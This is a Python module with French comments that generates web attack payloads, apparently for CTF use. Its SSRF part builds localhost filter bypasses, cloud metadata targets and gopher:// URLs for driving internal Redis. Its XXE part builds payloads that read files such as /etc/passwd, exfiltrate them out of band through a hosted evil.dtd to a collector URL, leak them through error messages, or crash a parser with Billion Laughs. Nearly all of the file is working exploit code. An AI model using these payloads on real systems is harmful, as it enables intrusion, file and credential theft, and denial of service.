"""Générateurs de payloads SSRF et XXE, en Python pur.

Deux grands classiques du web CTF :
- SSRF : contourner un filtre qui bloque « localhost / 127.0.0.1 » via des
  représentations alternatives de l'IP, des astuces d'URL, et du gopher:// pour
  parler à un service interne en TCP brut.
- XXE : injecter des entités XML externes pour lire un fichier, faire du SSRF,
  ou exfiltrer un fichier hors-bande (OOB) via une DTD externe.

Ce ne sont que des générateurs de texte : rien n'est envoyé. On copie le
payload utile dans la requête de la cible.
"""
from __future__ import annotations

from urllib.parse import quote, urlparse


# ── SSRF : contournements de 127.0.0.1 / localhost ─────────────────────────
def _ipv4_encodings(host: str = "127.0.0.1") -> list[dict]:
    """Représentations équivalentes de 127.0.0.1 (ou d'une autre IPv4)."""
    try:
        parts = [int(p) for p in host.split(".")]
        if len(parts) != 4 or any(p < 0 or p > 255 for p in parts):
            raise ValueError
    except ValueError:
        return []
    a, b, c, d = parts
    dword = (a << 24) | (b << 16) | (c << 8) | d
    out = [
        {"forme": "décimal (dword)", "valeur": str(dword)},
        {"forme": "hexadécimal", "valeur": hex(dword)},
        {"forme": "octets octaux", "valeur": f"0{a:o}.0{b:o}.0{c:o}.0{d:o}"},
        {"forme": "octets hexa", "valeur": f"0x{a:02x}.0x{b:02x}.0x{c:02x}.0x{d:02x}"},
        {"forme": "octal (dword)", "valeur": "0" + oct(dword)[2:]},
    ]
    if host == "127.0.0.1":
        out += [
            {"forme": "classe A courte", "valeur": "127.1"},
            {"forme": "zéros", "valeur": "0.0.0.0"},
            {"forme": "IPv6 loopback", "valeur": "[::1]"},
            {"forme": "IPv6-mapped", "valeur": "[::ffff:127.0.0.1]"},
            {"forme": "IPv6 0", "valeur": "[0:0:0:0:0:ffff:127.0.0.1]"},
        ]
    return out


def ssrf_bypasses(target_url: str, expected_host: str = "") -> dict:
    """Variantes d'URL pour contourner un filtre SSRF visant localhost.

    - target_url : l'URL interne qu'on veut atteindre (ex: http://127.0.0.1:80/admin)
    - expected_host : un hôte que le filtre, lui, accepte (ex: le domaine public
      de la cible), pour les astuces « @ » et « # ».
    """
    p = urlparse(target_url if "://" in target_url else "http://" + target_url)
    host = p.hostname or "127.0.0.1"
    scheme = p.scheme or "http"
    portpart = f":{p.port}" if p.port else ""
    path = p.path or "/"
    if p.query:
        path += "?" + p.query

    variants = []

    def add(label, url):
        variants.append({"astuce": label, "url": url})

    # 1. IP alternatives (si l'hôte est une IPv4 ou localhost)
    enc_host = "127.0.0.1" if host in ("localhost", "127.0.0.1") else host
    for enc in _ipv4_encodings(enc_host):
        add(f"IP {enc['forme']}", f"{scheme}://{enc['valeur']}{portpart}{path}")
    if host == "127.0.0.1" or host == "localhost":
        for alt in ("localhost", "0177.0.0.1", "127.0.0.1.nip.io"):
            add("nom alternatif", f"{scheme}://{alt}{portpart}{path}")

    # 2. Astuces d'URL avec un hôte « autorisé »
    if expected_host:
        add("userinfo @ (hôte réel ignoré)",
            f"{scheme}://{expected_host}@{host}{portpart}{path}")
        add("fragment # (coupe après le vrai hôte)",
            f"{scheme}://{host}{portpart}{path}#@{expected_host}")
        add("double @ (parsers divergents)",
            f"{scheme}://{expected_host}@{expected_host}@{host}{portpart}{path}")
        add("sous-domaine trompeur",
            f"{scheme}://{expected_host}.{host}{portpart}{path}")
        add("backslash (navigateur vs serveur)",
            f"{scheme}://{expected_host}\\@{host}{portpart}{path}")

    # 3. Divers contournements de parseurs
    add("point final (FQDN)", f"{scheme}://{host}.{portpart}{path}")
    add("encodage d'URL de l'hôte",
        f"{scheme}://{quote(host)}{portpart}{path}")

    notes = [
        "DNS rebinding : fais pointer un domaine à toi d'abord vers une IP "
        "publique (valide le filtre), puis vers 127.0.0.1 (TTL très court). "
        "Services : nip.io, sslip.io, ou un rebinder.",
        "Redirections : si l'appli suit les redirects, héberge une page qui "
        "redirige (302) vers http://127.0.0.1/ — le filtre ne voit que ton "
        "domaine au premier appel.",
        "Métadonnées cloud : AWS 169.254.169.254, GCP metadata.google.internal "
        "(169.254.169.254, en-tête Metadata-Flavor: Google).",
    ]
    return {
        "ok": True,
        "cible_interne": f"{scheme}://{host}{portpart}{path}",
        "nb_variantes": len(variants),
        "variantes": variants,
        "notes": notes,
    }


def ssrf_gopher(raw_request: str, host: str = "127.0.0.1", port: int = 6379,
                scheme_target: str = "http") -> dict:
    """Transforme une requête brute (lignes séparées par des retours) en URL
    gopher:// — pour parler à un service interne (Redis, un HTTP interne, SMTP)
    quand l'appli accepte gopher. CRLF encodés en %0D%0A.

    scheme_target : le protocole applicatif visé, juste indicatif ici.
    """
    # Normalise en CRLF et encode tout.
    body = raw_request.replace("\r\n", "\n").replace("\r", "\n")
    # Pour HTTP, s'assurer que les lignes finissent par CRLF et ajouter une
    # ligne vide finale si absente.
    lines = body.split("\n")
    payload = "\r\n".join(lines)
    if scheme_target == "http" and not payload.endswith("\r\n\r\n"):
        payload = payload.rstrip("\r\n") + "\r\n\r\n"
    encoded = quote(payload, safe="")
    # gopher ignore le premier octet après l'hôte/port (le « gopher type »),
    # d'où le _ initial classique.
    gopher = f"gopher://{host}:{port}/_{encoded}"
    return {
        "ok": True,
        "gopher_url": gopher,
        "requete_brute": payload,
        "verdict": (
            "Passe gopher_url comme valeur SSRF. Le service interne reçoit la "
            "requête brute en TCP. Pour Redis : enchaîne des commandes séparées "
            "par CRLF (ex: SET, CONFIG SET dir, SAVE)."
        ),
    }


# ── XXE : entités XML externes ─────────────────────────────────────────────
def xxe_payloads(target_file: str = "/etc/passwd", collab_url: str = "",
                 root_tag: str = "data") -> dict:
    """Génère les payloads XXE classiques.

    - target_file : fichier à lire côté serveur.
    - collab_url : ton URL de collecte (Burp Collaborator, webhook, serveur à
      toi) pour le SSRF et l'exfiltration hors-bande.
    """
    payloads = []

    def add(nom, quand, xml, dtd=None):
        item = {"nom": nom, "quand": quand, "xml": xml}
        if dtd:
            item["dtd_a_heberger"] = dtd
        payloads.append(item)

    add("Lecture de fichier (basique)",
        "Le résultat de la requête renvoie le contenu de l'élément injecté.",
        f'<?xml version="1.0"?>\n'
        f'<!DOCTYPE {root_tag} [\n'
        f'  <!ENTITY xxe SYSTEM "file://{target_file}">\n'
        f']>\n<{root_tag}>&xxe;</{root_tag}>')

    add("Lecture via wrapper PHP base64",
        "Cible en PHP : lit un fichier source sans casser le parseur XML "
        "(utile pour les fichiers contenant des < & >). Décode le base64 obtenu.",
        f'<?xml version="1.0"?>\n'
        f'<!DOCTYPE {root_tag} [\n'
        f'  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource={target_file}">\n'
        f']>\n<{root_tag}>&xxe;</{root_tag}>')

    if collab_url:
        add("SSRF via XXE",
            "Force le serveur à appeler une URL (interne ou à toi).",
            f'<?xml version="1.0"?>\n'
            f'<!DOCTYPE {root_tag} [\n'
            f'  <!ENTITY xxe SYSTEM "{collab_url}">\n'
            f']>\n<{root_tag}>&xxe;</{root_tag}>')

        dtd = (f'<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource={target_file}">\n'
               f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{collab_url}?x=%file;\'>">\n'
               f'%eval;\n%exfil;')
        add("Exfiltration hors-bande (OOB, blind)",
            "Aucune sortie visible : héberge la DTD ci-dessous sur ton serveur "
            "(collab_url doit pointer dessus), le fichier revient dans tes logs. "
            "Remplace l'URL de la DTD par l'adresse où tu l'héberges.",
            f'<?xml version="1.0"?>\n'
            f'<!DOCTYPE {root_tag} [\n'
            f'  <!ENTITY % remote SYSTEM "{collab_url}/evil.dtd">\n'
            f'  %remote;\n'
            f']>\n<{root_tag}>test</{root_tag}>',
            dtd=dtd)

        add("Erreur-based (fuite dans un message d'erreur)",
            "Pas d'OOB possible mais les erreurs sont renvoyées : le contenu du "
            "fichier apparaît dans le message d'erreur du parseur.",
            f'<?xml version="1.0"?>\n'
            f'<!DOCTYPE {root_tag} [\n'
            f'  <!ENTITY % file SYSTEM "file://{target_file}">\n'
            f'  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM \'file:///nonexistent/%file;\'>">\n'
            f'  %eval;\n  %error;\n'
            f']>\n<{root_tag}>test</{root_tag}>')

    add("Billion Laughs (déni de service — à éviter sauf si demandé)",
        "Gonfle la mémoire par entités imbriquées. Peut faire tomber la cible : "
        "n'utilise que si le défi le demande explicitement.",
        '<?xml version="1.0"?>\n<!DOCTYPE lolz [\n'
        '  <!ENTITY lol "lol">\n'
        '  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">\n'
        '  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">\n'
        ']>\n<lolz>&lol3;</lolz>')

    notes = []
    if not collab_url:
        notes.append("Ajoute une URL de collecte (collab_url) pour débloquer le "
                     "SSRF, l'exfiltration OOB et l'erreur-based.")
    notes.append("Content-Type de la requête : souvent application/xml ou text/xml. "
                 "Si l'appli attend du JSON, teste quand même en changeant le "
                 "Content-Type.")
    return {"ok": True, "fichier_cible": target_file,
            "collab_url": collab_url or "(non fourni)",
            "nb_payloads": len(payloads), "payloads": payloads, "notes": notes}
